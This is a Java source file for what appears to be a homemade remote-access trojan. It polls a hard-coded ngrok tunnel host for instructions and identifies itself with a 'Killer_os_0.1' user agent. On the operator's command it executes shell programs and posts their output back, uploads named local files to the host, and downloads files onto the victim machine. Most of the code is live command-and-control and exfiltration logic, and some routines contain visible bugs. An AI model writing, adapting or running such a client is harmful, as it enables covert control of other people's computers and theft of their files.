
import java.net.HttpURLConnection;
import java.net.URL;
import java.io.*;

public class Learnclient{
	private String url;
	private int port;
	Data d=new Data();
        String webtunnel=d.getUrl();
        String skip_inter=d.getSkip();

public Learnclient(String url,int port){
	this.url=url;
	this.port=port;}
public static void main(String[] args){
	while(true){
	try{
	Data d=new Data();
        String webtunnel=d.getUrl();
        String skip_inter=d.getSkip();
	Learnclient lc=new Learnclient(webtunnel + "/poll" + "?" + skip_inter,8000);
	URL url=new URL(lc.url);
	HttpURLConnection con=(HttpURLConnection) url.openConnection();
	con.setRequestMethod("GET");
	con.setRequestProperty("Client_Id","abc123");
	con.setRequestProperty("User-agent","Killer_os_0.1");
//	con.connect();
	int code = con.getResponseCode();
        System.out.print("");
	InputStreamReader ir=new InputStreamReader(con.getInputStream());
	int data;
	String int_char="";
	String val="";
	while((data=ir.read())!=-1){System.out.print((char) data);
	val+=(char) data;
	int_char+=data;}
	if(val.equals("hi")){System.out.println("client sends hi");command("hello this is  client message");
	}
	if(val.endsWith("b**")){bashCommand(val);}
	if(val.startsWith("send")){
	System.out.print(int_char);
	String[] spliter=val.split(" ");
	String splitdata=spliter[1];
	saveFile(splitdata);}
	if(val.startsWith("get")){String[] cmd=val.split(" ");
	String fileName=cmd[1];
	sendFile(fileName);}
	ir.close();
	
	}

	catch (Exception e){System.out.println(" error : " + e);}
	}}
public static void command(String message){
try{
	Data d=new Data();
        String webtunnel=d.getUrl();
        String skip_inter=d.getSkip();
        Learnclient lc=new Learnclient(webtunnel + "/send" + "?" + skip_inter,8000);
        URL url=new URL(lc.url);
        HttpURLConnection con=(HttpURLConnection) url.openConnection();
        con.setRequestMethod("POST");
        con.setRequestProperty("Client_Id","abc123");
        con.setRequestProperty("User-agent","Killer_os_0.1");
	con.setDoOutput(true);
	OutputStreamWriter or=new OutputStreamWriter(con.getOutputStream());
	or.write(message);
	or.flush();
	or.close();
//        con.connect();
        int code = con.getResponseCode();
        System.out.println("");
        InputStreamReader ir=new InputStreamReader(con.getInputStream());
        int data;
        String val="";
        while((data=ir.read())!=-1){System.out.print((char) data);
        val+=(char) data;}
	ir.close();}

        catch (Exception e){System.out.println(" error : " + e);}
        }
public static void sendFile(String filename){
	try{
	Data d=new Data();
        String webtunnel=d.getUrl();
        String skip_inter=d.getSkip();
        Learnclient lc=new Learnclient(webtunnel + "/file" + "?" + skip_inter,8000);
        URL url=new URL(lc.url);
        HttpURLConnection con=(HttpURLConnection) url.openConnection();
        con.setRequestMethod("POST");
        con.setRequestProperty("Client_Id","abc123");
        con.setRequestProperty("User-agent","Killer_os_0.1");
	con.setRequestProperty("Error_code","noerr");
	con.setRequestProperty("File-name",filename);
	con.setRequestProperty("File-length",filename.length()+"");
        con.setDoOutput(true);
        OutputStream or=con.getOutputStream();
        FileInputStream fr=new FileInputStream(filename);
	int data;
	while((data=fr.read())!=-1){
	or.write(data);}
        or.flush();
        or.close();
//        con.connect();
        int code = con.getResponseCode();
        System.out.println("");
        InputStreamReader ir=new InputStreamReader(con.getInputStream());
        int content;
        String val="";
        while((content=ir.read())!=-1){System.out.print((char) content);
        val+=(char) content;}
        ir.close();}
catch (Exception e){System.out.println(" error : " + e);
	error(e+"");}
        }

public static void error(String error_message){
try{	Data d=new Data();
        String webtunnel=d.getUrl();
        String skip_inter=d.getSkip();
        Learnclient lc=new Learnclient(webtunnel + "/error" + "?" + skip_inter,8000);
        URL url=new URL(lc.url);
        HttpURLConnection con=(HttpURLConnection) url.openConnection();
        con.setRequestMethod("POST");
        con.setRequestProperty("Client_Id","abc123");
        con.setRequestProperty("User-agent","Killer_os_0.1");
        con.setDoOutput(true);
        OutputStreamWriter or=new OutputStreamWriter(con.getOutputStream());
        or.write(error_message);
        or.flush();
        or.close();
//        con.connect();
        int code = con.getResponseCode();
        System.out.println("");
        InputStreamReader ir=new InputStreamReader(con.getInputStream());
        int data;
        String val="";
        while((data=ir.read())!=-1){System.out.print((char) data);
        val+=(char) data;}
        ir.close();}

        catch (Exception e){System.out.println(" error section exception : " + e);}

}


public String getSavedUrl(String website){
        while(true){
        try{
        URL url=new URL(website);
        HttpURLConnection con=(HttpURLConnection) url.openConnection();
        con.setRequestMethod("GET");
        con.setRequestProperty("Client_Id","abc123");
        con.setRequestProperty("User-agent","python_os_0.1");
        int code = con.getResponseCode();
        if(code>=200 && code <=300){
        InputStreamReader ir=new InputStreamReader(con.getInputStream());
        int data;
        String url_output="";
        while((data=ir.read())!=-1){System.out.print((char) data);
        url_output+=(char) data;}
        return url_output;      
        }}
        catch(Exception e){System.out.println("Network not available: " + e);
        try{Thread.sleep(2);}
        catch(Exception e2){System.out.println("Error from the second except " + e2);}}
        }}

public String filterUrl(String website){
        while(true){
        try{
        URL url=new URL(website);
        HttpURLConnection con=(HttpURLConnection) url.openConnection();
        con.setRequestMethod("GET");
        con.setRequestProperty("Client_Id","abc123");
        con.setRequestProperty("User-agent","Killer_os_0.1");
        int code = con.getResponseCode();
        if(code>=200 && code <=300){
        InputStreamReader ir=new InputStreamReader(con.getInputStream());
        int data;
        String url_output="";
        while((data=ir.read())!=-1){System.out.print((char) data);
        url_output+=(char) data;}
        //filter the url out. Look for new url inside received
	int index=url_output.indexOf("ngrok forwarding url");
	String real_url=url_output.substring(index,index+20);
	return real_url;
        }}
        catch(Exception e){System.out.println("Network not available: " + e);
        try{Thread.sleep(2);}
        catch(Exception e2){System.out.println("Error from the second except" + e2);}}
        }}


//
public static void bashCommand(String command){
try{	Data d=new Data();
        String webtunnel=d.getUrl();
        String skip_inter=d.getSkip();
	String[] message=command.split(" ");
        String program=message[0];
        String com=message[1];
	ProcessBuilder pb=new ProcessBuilder(program,com);
        Process process=pb.start();
	InputStream in=process.getInputStream();
        Learnclient lc=new Learnclient(webtunnel + "/send" + "?" + skip_inter,8000);
        URL url=new URL(lc.url);
        HttpURLConnection con=(HttpURLConnection) url.openConnection();
        con.setRequestMethod("POST");
        con.setRequestProperty("Client_Id","abc123");
        con.setRequestProperty("User-agent","Killer_os_0.1");
        con.setDoOutput(true);
	int data;
        OutputStream or=con.getOutputStream();
	while((data=in.read())!=-1){
	or.write(data);}
        or.flush();
        or.close();
        int code = con.getResponseCode();
        System.out.println("");
        InputStreamReader ir=new InputStreamReader(con.getInputStream());
        int builder_data;
        String val="";
        while((builder_data=ir.read())!=-1){System.out.print((char) data);
        val+=(char) data;}
        ir.close();}

        catch (Exception e){System.out.println(" error : " + e);
	error(e+"");}
	}
//
public static void saveFile(String filename){
        try{
	Data d=new Data();
        String webtunnel=d.getUrl();
        String skip_inter=d.getSkip();
        Learnclient lc=new Learnclient(webtunnel + "/sendfile" + "?" + skip_inter,8000);
        URL url=new URL(lc.url);
        HttpURLConnection con=(HttpURLConnection) url.openConnection();
        con.setRequestMethod("POST");
        con.setRequestProperty("Client_Id","abc123");
        con.setRequestProperty("User-agent","K_os_0.1");
        con.setRequestProperty("Error_code","noerr");
        con.setRequestProperty("File-name",filename);
        con.setDoOutput(true);
        OutputStream or=con.getOutputStream();
        FileOutputStream fo=new FileOutputStream(filename);
        int data;
	or.write(filename.getBytes());
        or.flush();
        or.close();
//        con.connect();
        int code = con.getResponseCode();
        System.out.println("");
        InputStream ir=con.getInputStream();
        int content;
        while((content=ir.read())!=-1){System.out.print((char) content);
	fo.write(content);}
	fo.close();
        ir.close();}
catch (Exception e){System.out.println(" error : " + e);
        error(e+"");}
        }

//
}

public class Data{
	private final String webtunnel="https://c201875ebe51.ngrok-free.app";
	private final String skip_inter="ngrok-skip-browser-warning";
Data(){}
public String getUrl(){return webtunnel;}
public String getSkip(){return skip_inter;}
}
